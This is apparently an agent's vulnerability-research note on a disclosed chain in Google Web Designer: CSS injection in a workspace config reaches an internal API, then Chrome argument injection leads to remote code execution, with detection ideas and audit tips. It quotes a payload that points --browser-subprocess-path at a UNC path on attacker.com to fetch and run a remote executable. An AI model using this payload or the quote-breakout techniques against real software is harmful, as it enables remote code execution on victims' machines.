---
agent: vuln
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 46
single_source_claims: 30
uncited_claims: 16
confidence: low
from_proposal: 20261113-082909.json
---

# CSS Injection to RCE via Internal API and Command-Line Injection

## When it applies
- Auditing desktop applications built on CEF (Chromium Embedded Framework) or Electron
- Investigating CSS injection vulnerabilities in thick clients
- Reviewing configuration file parsers that accept CSS or HTML
- Hunting for internal HTTP APIs exposed to web contexts

## Root cause in one sentence
Application parses user-controlled CSS (in config files, templates, or user preferences) without proper sanitization, enabling url() injection that accesses internal HTTP APIs not meant to be reachable from CSS contexts, which in turn accept command-line arguments that can be injected to achieve code execution.

## How it was found
Code audit of Google Web Designer's custom color palette parsing logic in gwd_workspace.json configuration file revealed that solid colors were safely parsed via regex, but gradient definitions were only loosely validated by property name matching before being dumped into style attributes verbatim. [ca4bd8ad1aaa4e5d-vuln]

## Trust boundaries
- **User-controlled configuration/template data → CSS rendering context**: Config files, saved preferences, or template data should not allow arbitrary CSS that can reference internal APIs
- **CSS url() → Internal HTTP API**: Internal APIs meant for JavaScript should not be accessible from CSS contexts via url()
- **Internal API parameters → System command execution**: Parameters from internal APIs should be validated before being passed to subprocess creation or command-line construction
- **Local file paths → Remote UNC paths**: On Windows, APIs accepting file paths may transparently handle UNC paths, enabling remote code fetch [ca4bd8ad1aaa4e5d-vuln]

## Investigation path

### Finding CSS injection in configuration/template parsers
1. **Identify all config files and templates that accept CSS**: Search for file formats containing style attributes, CSS properties, or HTML with inline styles. Common targets: user preferences, saved workspaces, custom themes, document templates. [ca4bd8ad1aaa4e5d-vuln]
2. **Trace CSS parsing logic**: For each CSS-accepting input, identify the parsing code. Check if it uses strict parsing (CSS parser library) or loose validation (regex property matching, string manipulation). [ca4bd8ad1aaa4e5d-vuln]
3. **Test CSS url() injection**: Craft inputs with `background: url(...)`, `border-image: url(...)`, or other CSS properties accepting URLs. Test if these trigger network requests and to which destinations they can connect. [ca4bd8ad1aaa4e5d-vuln]

### Enumerating internal HTTP APIs
4. **Search for internal hostnames and protocol handlers**: In CEF/Electron apps, check for custom protocol handlers (chrome-extension://, app://, etc.) and internal hostnames. Common patterns: localhost servers, named pipes exposed as HTTP, special hostnames like 'ninja-shell', 'api', 'internal'. [ca4bd8ad1aaa4e5d-vuln]
5. **Enumerate API endpoints**: Once an internal hostname is found, fuzz for API endpoints: /api/*, /internal/*, /_/*. Use CSS url() injection to test which endpoints are accessible from CSS contexts. [ca4bd8ad1aaa4e5d-vuln]
6. **Test GET-based endpoints**: CSS url() can only trigger GET requests. Identify which GET endpoints perform privileged operations: launching browsers, opening dialogs, spawning processes, accessing files. [ca4bd8ad1aaa4e5d-vuln]

### Exploiting command-line injection
7. **Identify subprocess creation endpoints**: Look for API endpoints that spawn external processes, especially browsers (Chrome, Edge, Firefox), file handlers, or shell commands. Check parameters that control executable paths, URLs, or command-line arguments. [ca4bd8ad1aaa4e5d-vuln]
8. **Test quote-breakout for argument injection**: When you control part of a command-line argument in quotes, inject a literal quote character to break out into new arguments. Test URL-encoding, JSON-escaping, and backslash-escaping variants to bypass input filters. [ca4bd8ad1aaa4e5d-vuln]
9. **Research target application arguments for code execution**: For Chrome/Chromium: --browser-subprocess-path, --renderer-cmd-prefix, --load-extension, --user-data-dir. For other apps, check documentation and source for arguments accepting paths or URLs. [ca4bd8ad1aaa4e5d-vuln]

### Achieving remote code execution
10. **Test UNC path support (Windows-specific)**: On Windows, when you need a predictable file path but can't know the victim's directory structure, test UNC paths (\\attacker.com\payload.exe). Many APIs that accept file paths transparently handle UNC paths, including Chrome's --browser-subprocess-path. [ca4bd8ad1aaa4e5d-vuln]
11. **Build full exploitation chain**: Construct malicious config file or template with CSS injection pointing to internal API with command-injection payload using UNC path. Test that opening/rendering the malicious file triggers remote code execution. [ca4bd8ad1aaa4e5d-vuln]

## Variant hypotheses
- **Other CSS-accepting inputs in the same application**: If config files are vulnerable, check document templates, theme files, style preferences, and any user-customizable UI elements that accept CSS. [ca4bd8ad1aaa4e5d-vuln]
- **Other CEF/Electron applications with internal APIs**: Enumerate other desktop apps built on CEF or Electron, especially those with: document/project editors, design tools, collaboration software, IDE extensions. Check for internal HTTP APIs and custom protocol handlers. [ca4bd8ad1aaa4e5d-vuln]
- **Other command-line arguments for code execution**: Beyond --browser-subprocess-path, test --renderer-cmd-prefix (Chrome), --attach-console (Firefox), --load-extension (loads unpacked extension), --disk-cache-dir (can influence loaded code), --proxy-server (can redirect to attacker-controlled resources). [ca4bd8ad1aaa4e5d-vuln]
- **Other file path parameters vulnerable to UNC injection**: In Windows applications, any API accepting file paths may handle UNC: file pickers, importers, plugin loaders, certificate stores, update installers. [ca4bd8ad1aaa4e5d-vuln]

## Exploitation
Google Web Designer allowed custom color gradients in gwd_workspace.json. Attacker crafted gradient definition with CSS url() pointing to internal ninja-shell API: `url(//ninja-shell/api/browser?url="--browser-subprocess-path=\\attacker.com\payload.exe")`. Opening the color swatch UI triggered:
1. CSS url() accessed internal /api/browser endpoint
2. Double-quote injection broke out of URL parameter into Chrome arguments
3. --browser-subprocess-path pointed to UNC path
4. Chrome fetched and executed remote payload over WebDAV [ca4bd8ad1aaa4e5d-vuln]

**Attack surface**: Requires victim to open malicious ad document package and click color picker Swatches UI during normal workflow. Easy mode templates could streamline interaction.

## Detection ideas
- **Monitor for CSS url() to internal hostnames**: Alert on style attribute rendering or CSS parsing that references internal protocol handlers, localhost, or non-standard hostnames (ninja-shell, api, internal).
- **Chrome subprocess monitoring (Windows)**: Alert on Chrome processes launched with --browser-subprocess-path pointing to UNC paths (\\hostname\...) or unusual local paths outside standard Chrome installation directories. [ca4bd8ad1aaa4e5d-vuln]
- **Chrome headless + subprocess path combination**: Flag Chrome command lines containing both --browser-subprocess-path and --headless together, especially when subprocess path is non-standard. [ca4bd8ad1aaa4e5d-vuln]
- **UNC path exploitation**: Monitor network connections from chrome.exe or other renderer processes to SMB/WebDAV shares (ports 445, 139) immediately before spawning unusual child processes. [ca4bd8ad1aaa4e5d-vuln]
- **Config file CSS validation**: In security-sensitive applications, reject or sanitize CSS url() in user-controlled config files, templates, and preferences.

## Pitfalls
- **CSS injection is often dismissed as low severity**: In web contexts, CSS injection is typically limited to UI spoofing or data exfiltration. In thick clients with internal APIs, it can be a direct path to RCE. [ca4bd8ad1aaa4e5d-vuln]
- **Loose validation is not sanitization**: Checking property names or using weak regex doesn't prevent CSS injection. Complex CSS values (gradients, filters, transforms) are hard to parse correctly, leading developers to use loose validation. [ca4bd8ad1aaa4e5d-vuln]
- **Internal APIs aren't protected by Same-Origin Policy**: In CEF/Electron apps, internal HTTP APIs may assume they're only accessible from privileged JavaScript contexts. CSS url() bypasses this assumption. [ca4bd8ad1aaa4e5d-vuln]
- **Quote-escaping may not prevent argument injection**: Test multiple encoding variants (URL-encoding, JSON-escaping, backslash-escaping) to find bypass techniques. [ca4bd8ad1aaa4e5d-vuln]

## Takeaways
- When auditing CEF or Electron apps, enumerate internal HTTP APIs (custom protocol handlers, localhost servers, special hostnames) and map which contexts can reach them—JavaScript fetch/XHR/WebSocket are obvious, but CSS url() is often overlooked. CSS injection can expose APIs meant only for privileged JS. [ca4bd8ad1aaa4e5d-vuln]
- To find variants of improper CSS sanitization: grep for style attribute construction, style.cssText assignments, or innerHTML that includes untrusted input in CSS contexts. Focus on gradient, filter, transform values—anything complex enough that devs might avoid strict parsing and instead do loose validation (property name checking, weak regex). [ca4bd8ad1aaa4e5d-vuln]
- In command-injection scenarios where you control part of an argument in quotes, always test injecting a literal quote character to break out into new arguments. Check URL-encoding, JSON-escaping, and backslash-escaping variants to bypass input filters. [ca4bd8ad1aaa4e5d-vuln]
- On Windows, when you need a predictable file path for exploitation but can't know the victim's directory structure, test UNC paths (\\attacker.com\payload). Many APIs that accept file paths transparently handle UNC, including Chrome's --browser-subprocess-path and similar subprocess launchers. This raises exploitability from local-path-dependent to remote. [ca4bd8ad1aaa4e5d-vuln]
- When assessing CEF/Electron apps, list all command-line arguments passed to spawned browser or node processes. Look for arguments that accept paths (--load-extension, --user-data-dir, --disk-cache-dir, --browser-subprocess-path, --renderer-cmd-prefix) or URLs (--app, --proxy-server). Each is a potential injection target if user input reaches it unsanitized. [ca4bd8ad1aaa4e5d-vuln]
- Chain-building tip: CSS injection + internal API + command injection is rare but powerful. When you find CSS injection in a thick client, immediately check for internal IPC/API surfaces reachable via url() and see if any spawn processes or access files. [ca4bd8ad1aaa4e5d-vuln]

## Open questions
- What is the full distribution of CEF/Electron apps with internal HTTP APIs accessible from web contexts?
- Are there automated tools to enumerate internal APIs in CEF/Electron applications?
- What other CSS properties besides url() can trigger behavior beyond rendering (resource hints, font loading, etc.)?
- How common is UNC path handling in non-Windows systems (Samba shares on Linux/macOS)?

## Sources
- ca4bd8ad1aaa4e5d-vuln: https://balintmagyar.com/articles/google-web-designer-css-injection-client-rce (Google Web Designer: CSS injection in gwd_workspace.json gradient parsing → ninja-shell internal API → /api/browser command injection → UNC path --browser-subprocess-path RCE)